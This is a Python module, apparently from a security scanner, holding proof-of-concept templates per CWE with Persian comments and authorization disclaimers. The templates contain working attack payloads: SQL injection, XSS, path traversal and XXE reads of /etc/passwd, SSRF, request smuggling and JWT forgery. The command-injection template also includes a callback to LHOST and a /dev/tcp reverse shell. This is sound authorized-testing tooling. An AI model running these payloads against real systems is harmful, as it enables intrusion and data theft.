"""
قالب‌های PoC — جایگزین بدون هزینه برای «نوشتن PoC با مدل زبانی» در OpenHack.

قانون مهم OpenHack که اینجا هم رعایت می‌شود:
    اسکن سورس، PoC را فقط *می‌نویسد* و هرگز اجرا نمی‌کند.

هر قالب چند placeholder دارد:
    {target}   آدرس پایه هدف (مثلاً http://localhost:18080)
    {param}    نام پارامتر آسیب‌پذیر
    {payload}  مقدار تستی
"""

from __future__ import annotations

POC_DISCLAIMER = (
    "این PoC فقط برای بازتولید دستی روی نمونه‌ای است که مالک آن هستید "
    "یا مجوز کتبی تست آن را دارید. ShadowScanner آن را اجرا نکرده است."
)

POC_LANGUAGES = ("bash", "python", "http")

DEFAULT_POC = """# PoC — {title}
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) درخواست را دستی بازتولید کنید:
curl -i "{target}" | head -n 40

# ۲) شواهد گزارش‌شده را با پاسخ سرور مقایسه کنید.
"""

_POC_TEMPLATES: dict[str, str] = {
    "CWE-89": """# PoC — SQL Injection
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) نسخه پایه (رفتار عادی)
curl -s "{target}" | head -c 400

# ۲) تزریق کوتیشن برای دیدن خطای SQL
curl -s --get --data-urlencode "{param}='" "{target}" | head -c 600

# ۳) بررسی Boolean-based (دو پاسخ باید متفاوت باشند)
curl -s --get --data-urlencode "{param}=1 AND 1=1" "{target}" | wc -c
curl -s --get --data-urlencode "{param}=1 AND 1=2" "{target}" | wc -c
""",
    "CWE-79": """# PoC — Cross-Site Scripting (Reflected)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) نشانگر بی‌خطر برای بررسی بازتاب
curl -s --get --data-urlencode "{param}=shsxq9z" "{target}" | grep -o "shsxq9z" | head

# ۲) اگر نشانگر خام در پاسخ HTML برگشت، تگ اسکریپت را تست کنید
curl -s --get --data-urlencode '{param}=shsxq9z<script>alert(1)</script>' "{target}" | grep -o "<script>alert(1)</script>"
""",
    "CWE-601": """# PoC — Open Redirect
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) بدون دنبال‌کردن Redirect، هدر Location را ببینید:
curl -s -o /dev/null -D - --get --data-urlencode "{param}={payload}" "{target}" | grep -i "^location"

# ۲) اگر Location به دامنه بیرونی اشاره کرد، یافته تأیید است.
""",
    "CWE-347": """# PoC — JWT (CWE-347)
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) هدر توکن را دیکد کنید (بدون کلید):
echo '<header-b64>' | base64 -d 2>/dev/null; echo

# ۲) نسخه‌ی alg=none با امضای خالی بسازید و با همان کوکی/هدر بفرستید:
curl -s -H 'Cookie: jwt_tok=<header-b64>.<payload-b64>.' "{target}" -i | head -n 20

# ۳) رمز ضعیف را با واژه‌نامه‌ی رایج حدس بزنید (hashcat -m 16500 token.jwt wordlist.txt)
""",
    "CWE-352": """# PoC — CSRF (CWE-352)
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# یک صفحه‌ی محلی بسازید و در حالی که در مرورگر به سایت لاگین هستید باز کنید:
# <form method="POST" action="{target}"><input name="<param>" value="x"><input type="submit"></form>
# <script>document.forms[0].submit()</script>
""",
    "CWE-78": """# PoC — Command Injection (CWE-78)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) زمان‌گیری پایه
time curl -s --get --data-urlencode "{param}=127.0.0.1" "{target}" > /dev/null

# ۲) تزریق sleep (پاسخ باید ~۵ ثانیه طول بکشد)
time curl -s --get --data-urlencode "{param}=127.0.0.1;sleep 5;" "{target}" > /dev/null

# ۳) اثبات اجرای فرمان با callback (جای LHOST را IP خودتان بگذارید):
#    python3 -m http.server 8000   ← روی ماشین شما
curl -s --get --data-urlencode "{param}=127.0.0.1;curl http://LHOST:8000/shs" "{target}"

# ۴) فقط در جلسه‌ی مجاز و به‌صورت دستی — شل تعاملی (ابتدا روی ماشین شما: nc -lvnp 4444):
# curl -s --get --data-urlencode "{param}=127.0.0.1;bash -i >& /dev/tcp/LHOST/4444 0>&1" "{target}"
""",
    "CWE-22": """# PoC — Path Traversal (CWE-22)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s --get --data-urlencode "{param}=../../../../etc/passwd" "{target}" | grep root:
""",
    "CWE-644": """# PoC — Host Header Injection (CWE-644)
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -H 'X-Forwarded-Host: shadowscan-probe.example' "{target}" | grep shadowscan-probe.example
curl -s -H 'Host: shadowscan-probe.example' "{target}" | grep shadowscan-probe.example
""",
    "CWE-918": """# PoC — SSRF (CWE-918)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) یک listener روی ماشین خودتان باز کنید: python3 -m http.server 8000
# ۲) آدرس آن را تزریق کنید و لاگ listener را ببینید:
curl -s --get --data-urlencode "{param}=http://<your-ip>:8000/ssrf-test" "{target}"
# ۳) فایل محلی (اگر scheme file مجاز باشد):
curl -s --get --data-urlencode "{param}=file:///etc/passwd" "{target}" | grep root:
""",
    "CWE-611": """# PoC — XXE (CWE-611)
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -X POST "{target}" -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
""",
    "CWE-93": """# PoC — CRLF Injection (CWE-93)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -i "{target}&{param}=x%0d%0aX-ShadowScan-Probe:%201" | grep -i x-shadowscan-probe
""",
    "CWE-639": """# PoC — IDOR (CWE-639)
# هدف: {target}   پارامتر: {param}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# با حساب کاربر A وارد شوید، سپس شناسه‌ی شیء کاربر B را بخواهید:
curl -s -b cookies.txt "{target}" | grep -o '"owner" *: *"[^"]*"'
curl -s -b cookies.txt "{target}" | sed 's/{param}=<id-A>/{param}=<id-B>/' | grep -o '"owner" *: *"[^"]*"'
""",
    "CWE-434": """# PoC — Unrestricted File Upload (CWE-434)
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# ۱) یک فایل متن ساده با پسوند اجرایی بسازید (بدون کد)
echo "probe" > probe.php
# ۲) آپلود کنید و مسیر برگشتی را ببینید
curl -s -F "file=@probe.php" "{target}"
# ۳) اگر مسیر برگشت، آن را GET کنید
curl -s "{target}/uploads/probe.php"
# توجه: فایل بالا فقط یک متن است. برای اثبات اجرا همان فایل echo-proof اسکنر کافی است؛
# فایل با قابلیت اجرای فرمان (webshell) را فقط به‌صورت دستی و در جلسه‌ی مجاز قرار دهید.
""",
    "CWE-444": """# PoC — HTTP Request Smuggling (CWE-444)
# هدف: {target}
# هشدار: فقط روی محیط آزمایشگاهی/مجاز اجرا کنید؛ می‌تواند درخواست کاربران دیگر را مختل کند.

# با netcat یک درخواست با هدرهای متناقض و بلافاصله یک درخواست عادی بفرستید:
printf 'POST / HTTP/1.1\r\nHost: HOST\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX' | nc -q 2 HOST 80
# اگر پاسخ دوم (یا timeout) متعلق به پیشوند قاچو بود، زنجیره‌ی پروکسی desync دارد.
""",
    "CWE-538": """# PoC — افشای فایل حساس
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -i "{target}" | head -n 30
# اگر محتوای فایل برگشت، دسترسی این مسیر را در وب‌سرور ببندید.
""",
    "CWE-693": """# PoC — متد HTTP غیرضروری / هدرهای امنیتی
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

# متدهای مجاز:
curl -s -i -X OPTIONS "{target}" | grep -i "^allow"

# فعال بودن TRACE (اثبات XST):
curl -s -i -X TRACE "{target}" | head -n 20
""",
    "CWE-548": """# PoC — Directory Listing
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s "{target}" | grep -i "Index of /"
""",
    "CWE-200": """# PoC — افشای اطلاعات
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -i "{target}" | head -n 40
""",
    "CWE-942": """# PoC — CORS بیش از حد باز
# هدف: {target}
# هشدار: فقط روی نمونه مجاز اجرا کنید.

curl -s -i -H "Origin: https://example.invalid" "{target}" | grep -i "access-control-allow"
""",
}


def render_poc(
    cwe_id: str,
    target: str,
    param: str = "",
    payload: str = "",
    title: str = "",
) -> str:
    """
    متن PoC را برای یک CWE برمی‌گرداند. اگر قالبی نبود، قالب پیش‌فرض
    برگردانده می‌شود تا هر یافته حداقل یک اسکریپت بازتولید داشته باشد.
    """
    template = _POC_TEMPLATES.get(cwe_id) or DEFAULT_POC

    values = {
        "target": target or "http://TARGET",
        "param": param or "PARAM",
        "payload": payload or "https://example.invalid/poc",
        "title": title or cwe_id or "finding",
    }

    body = template
    for key, value in values.items():
        body = body.replace("{" + key + "}", str(value))

    return f"{body}\n# {POC_DISCLAIMER}\n"


def has_template(cwe_id: str) -> bool:
    """آیا برای این CWE قالب اختصاصی داریم؟"""
    return cwe_id in _POC_TEMPLATES


# ──────────────────────────────────────────────
# قالب PoC برای یافته‌های اسکن سورس (فاز ۴)
# ──────────────────────────────────────────────
SOURCE_POC_TEMPLATE = """# بازتولید دستی یافته — {title}
# فایل: {file}:{line}
# {cwe}
# هشدار: فقط روی نمونه‌ای که مالک آن هستید یا مجوز تست دارید.

# کد مشکوک:
{code}

# گام پیشنهادی بررسی (اجرا نشده است):
{hint}

# {disclaimer}
"""


def render_source_poc(
    *,
    title: str,
    file: str,
    line: int,
    cwe_id: str,
    code: str,
    hint: str = "",
) -> str:
    """
    متن بازتولید دستی برای یک یافته سورس. هیچ کدی در اینجا اجرا نمی‌شود
    (همان قانون OpenHack: اسکن سورس PoC را فقط می‌نویسد).
    """
    cleaned_code = "\n".join(
        f"  {row}" for row in (code or "").splitlines()[:12]
    ) or "  (بدون جزئیات)"

    body = SOURCE_POC_TEMPLATE
    values = {
        "{title}": title or "finding",
        "{file}": file or "(unknown file)",
        "{line}": str(line),
        "{cwe}": cwe_id or "CWE-200",
        "{code}": cleaned_code,
        "{hint}": hint or "کد را بازبینی کنید و مسیر داده تا نقطه حساس را دنبال کنید.",
        "{disclaimer}": POC_DISCLAIMER,
    }

    for key, value in values.items():
        body = body.replace(key, value)

    return body
